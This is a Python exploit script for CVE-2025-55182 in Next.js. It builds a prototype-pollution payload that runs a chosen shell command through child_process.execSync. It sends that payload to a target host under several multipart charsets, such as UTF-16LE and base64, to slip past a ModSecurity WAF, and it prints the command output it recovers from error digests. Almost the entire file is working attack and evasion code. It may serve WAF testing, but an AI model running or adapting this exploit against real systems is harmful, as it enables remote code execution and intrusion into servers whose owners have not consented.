#!/usr/bin/env python3
"""
Multi-charset WAF bypass test — CVE-2025-55182

Tests which character encodings can bypass a WAF while still being decoded
correctly by Busboy (the multipart parser used by Next.js).

Busboy's explicit charset support (from lib/utils.js getDecoder()):
  - utf-8, utf8                              → Buffer.utf8Slice
  - latin1, ascii, iso-8859-1, windows-1252  → Buffer.latin1Slice
  - utf-16le, utf16le, ucs-2, ucs2           → Buffer.ucs2Slice
  - base64                                   → Buffer.base64Slice
  - anything else                            → TextDecoder fallback

For WAF bypass, we need an encoding where:
  1. ASCII characters like __proto__, process, execSync are encoded as
     multi-byte sequences (containing null bytes or non-ASCII bytes)
  2. Busboy can decode it back to the original string

Usage:
  python3 test_charsets.py [host] [cmd]
  python3 test_charsets.py https://localhost id
"""

import sys, json, uuid, re, warnings, codecs
import requests

warnings.filterwarnings("ignore")

TARGET = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://localhost"
CMD    = sys.argv[2] if len(sys.argv) > 2 else "id"

GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
BLUE   = "\033[94m"
CYAN   = "\033[96m"
DIM    = "\033[2m"
BOLD   = "\033[1m"
RESET  = "\033[0m"

def label(color, tag, msg):
    print(f"{color}[{tag}]{RESET} {msg}")


# ── Payload ──────────────────────────────────────────────────────────────────

def _flight_fields(cmd: str) -> dict:
    safe = cmd.replace("\\", "\\\\").replace("'", "\\'")
    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{safe}',{{timeout:5000}}).toString().trim();"
        f"throw Object.assign(new Error('NEXT_REDIRECT'),{{digest:`${{res}}`}});"
    )
    field_0 = json.dumps({
        "then":   "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value":  '{"then": "$B0"}',
        "_response": {
            "_prefix":   prefix,
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })
    return {"0": field_0, "1": '"$@0"'}


# ── Encoding helpers ─────────────────────────────────────────────────────────

CHARSETS = {
    # ── Busboy explicit support ──────────────────────────────────────────
    "UTF-8": {
        "encode": lambda s: s.encode("utf-8"),
        "busboy": "explicit",
        "waf_bypass": False,
        "note": "Baseline — WAF reads ASCII natively",
    },
    "Latin1": {
        "encode": lambda s: s.encode("latin-1"),
        "busboy": "explicit",
        "waf_bypass": False,
        "note": "Single-byte superset of ASCII — WAF reads it fine",
    },
    "UTF-16LE": {
        "encode": lambda s: s.encode("utf-16-le"),
        "busboy": "explicit (ucs2Slice)",
        "waf_bypass": True,
        "note": "Known working bypass: every ASCII char gets a 0x00 high byte",
    },
    "Base64": {
        "encode": lambda s: codecs.encode(s.encode("utf-8"), "base64").replace(b"\n", b""),
        "busboy": "explicit (base64Slice)",
        "waf_bypass": True,
        "note": "Busboy decodes base64 fields; WAF sees base64 gibberish",
    },

    # ── TextDecoder fallback candidates ──────────────────────────────────
    # These are NOT in Busboy's explicit list but MAY work via TextDecoder
    # if the .bind() bug doesn't apply (needs empirical test).
    "UTF-16BE": {
        "encode": lambda s: s.encode("utf-16-be"),
        "busboy": "TextDecoder fallback",
        "waf_bypass": True,
        "note": "Like UTF-16LE but big-endian; null byte is LOW byte",
    },
    "Shift_JIS": {
        "encode": lambda s: s.encode("shift_jis"),
        "busboy": "TextDecoder fallback",
        "waf_bypass": False,
        "note": "ASCII range is single-byte identical to ASCII",
    },
    "ISO-2022-JP": {
        "encode": lambda s: s.encode("iso-2022-jp"),
        "busboy": "TextDecoder fallback",
        "waf_bypass": False,
        "note": "ASCII mode is byte-identical to ASCII (escape sequences only for JP)",
    },
    "GB18030": {
        "encode": lambda s: s.encode("gb18030"),
        "busboy": "TextDecoder fallback",
        "waf_bypass": False,
        "note": "ASCII range is single-byte identical to ASCII",
    },
}


def _build_encoded_body(fields: dict, charset_name: str, encode_fn) -> tuple:
    """Build a multipart body with per-part charset declaration."""
    boundary = uuid.uuid4().hex
    parts = b""
    for name, value in fields.items():
        parts += (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{name}"\r\n'
            f"Content-Type: text/plain; charset={charset_name}\r\n\r\n"
        ).encode("ascii")
        parts += encode_fn(value)
        parts += b"\r\n"
    parts += f"--{boundary}--\r\n".encode("ascii")
    return parts, f"multipart/form-data; boundary={boundary}"


def _parse_digest(text: str) -> str | None:
    m = re.search(r'"digest"\s*:\s*"([^"]*)"', text)
    return m.group(1) if m else None


def _show_bytes(data: bytes, label_str: str, max_bytes: int = 40):
    """Show hex dump of encoded __proto__ for analysis."""
    excerpt = data[:max_bytes]
    hex_str = " ".join(f"{b:02x}" for b in excerpt)
    if len(data) > max_bytes:
        hex_str += " …"
    print(f"  {DIM}{label_str}: {hex_str}{RESET}")


# ── Main test loop ───────────────────────────────────────────────────────────

def test_charset(charset_name: str, info: dict, fields: dict):
    encode_fn = info["encode"]
    busboy_support = info["busboy"]
    expected_bypass = info["waf_bypass"]

    print(f"{BOLD}{'─' * 70}{RESET}")
    label(BLUE, charset_name, f"Busboy: {busboy_support} | WAF bypass expected: {expected_bypass}")
    print(f"  {DIM}{info['note']}{RESET}")

    # Show how __proto__ looks in this encoding
    try:
        proto_bytes = encode_fn("__proto__")
        _show_bytes(proto_bytes, "__proto__ encoded")
    except Exception as e:
        label(RED, "SKIP", f"Cannot encode payload: {e}")
        print()
        return None

    # Build and send
    try:
        body, ct = _build_encoded_body(fields, charset_name, encode_fn)
        r = requests.post(
            f"{TARGET}/",
            data=body,
            headers={"Next-Action": "x", "Content-Type": ct},
            verify=False,
            timeout=10,
        )
    except Exception as e:
        label(RED, "ERR", str(e))
        print()
        return None

    result = {
        "charset": charset_name,
        "status": r.status_code,
        "waf_blocked": r.status_code == 403,
        "rce": False,
        "digest": None,
    }

    if r.status_code == 403:
        label(RED, "403", "WAF blocked")
    elif r.status_code == 500:
        digest = _parse_digest(r.text)
        if digest:
            result["rce"] = True
            result["digest"] = digest
            label(GREEN, "RCE", f"Command output: {CYAN}{digest!r}{RESET}")
        else:
            # 500 but no digest — Busboy probably failed to decode, Next.js errored
            label(YELLOW, "500", "Server error — Busboy likely failed to decode")
            body_excerpt = r.text[:200]
            print(f"  {DIM}Body: {body_excerpt}{RESET}")
    elif r.status_code == 200:
        label(YELLOW, "200", "Reached Next.js but no error — payload didn't trigger RCE")
        body_excerpt = r.text[:200]
        print(f"  {DIM}Body: {body_excerpt}{RESET}")
    else:
        label(YELLOW, str(r.status_code), f"Unexpected status")
        body_excerpt = r.text[:200]
        print(f"  {DIM}Body: {body_excerpt}{RESET}")

    print()
    return result


if __name__ == "__main__":
    print(f"\n{BOLD}{BLUE}Multi-Charset WAF Bypass Test — CVE-2025-55182{RESET}")
    print(f"Target  : {TARGET}")
    print(f"Command : {CMD!r}")
    print(f"Charsets: {len(CHARSETS)}")
    print(f"Stack   : ModSecurity (CRS, exclusions active) → nginx → Next.js 16.0.6\n")

    fields = _flight_fields(CMD)
    results = []

    for charset_name, info in CHARSETS.items():
        r = test_charset(charset_name, info, fields)
        if r:
            results.append(r)

    # ── Summary table ────────────────────────────────────────────────────
    print(f"\n{BOLD}{'=' * 70}{RESET}")
    print(f"{BOLD}Summary{RESET}\n")
    print(f"  {'Charset':<16} {'Status':>6}  {'WAF':>8}  {'RCE':>5}  {'Digest'}")
    print(f"  {'─' * 16} {'─' * 6}  {'─' * 8}  {'─' * 5}  {'─' * 20}")
    for r in results:
        waf = f"{RED}BLOCK{RESET}" if r["waf_blocked"] else f"{GREEN}PASS{RESET} "
        rce = f"{GREEN}YES{RESET}  " if r["rce"] else f"{DIM}no{RESET}   "
        digest = r["digest"][:30] if r["digest"] else "—"
        print(f"  {r['charset']:<16} {r['status']:>6}  {waf}  {rce}  {DIM}{digest}{RESET}")

    # Count successful bypasses
    bypasses = [r for r in results if r["rce"]]
    blocked  = [r for r in results if r["waf_blocked"]]
    failed   = [r for r in results if not r["rce"] and not r["waf_blocked"]]

    print(f"\n  {GREEN}RCE confirmed{RESET}: {len(bypasses)} charsets")
    print(f"  {RED}WAF blocked{RESET}:   {len(blocked)} charsets")
    print(f"  {YELLOW}Other{RESET}:         {len(failed)} charsets (decode failure / no trigger)")
    print()
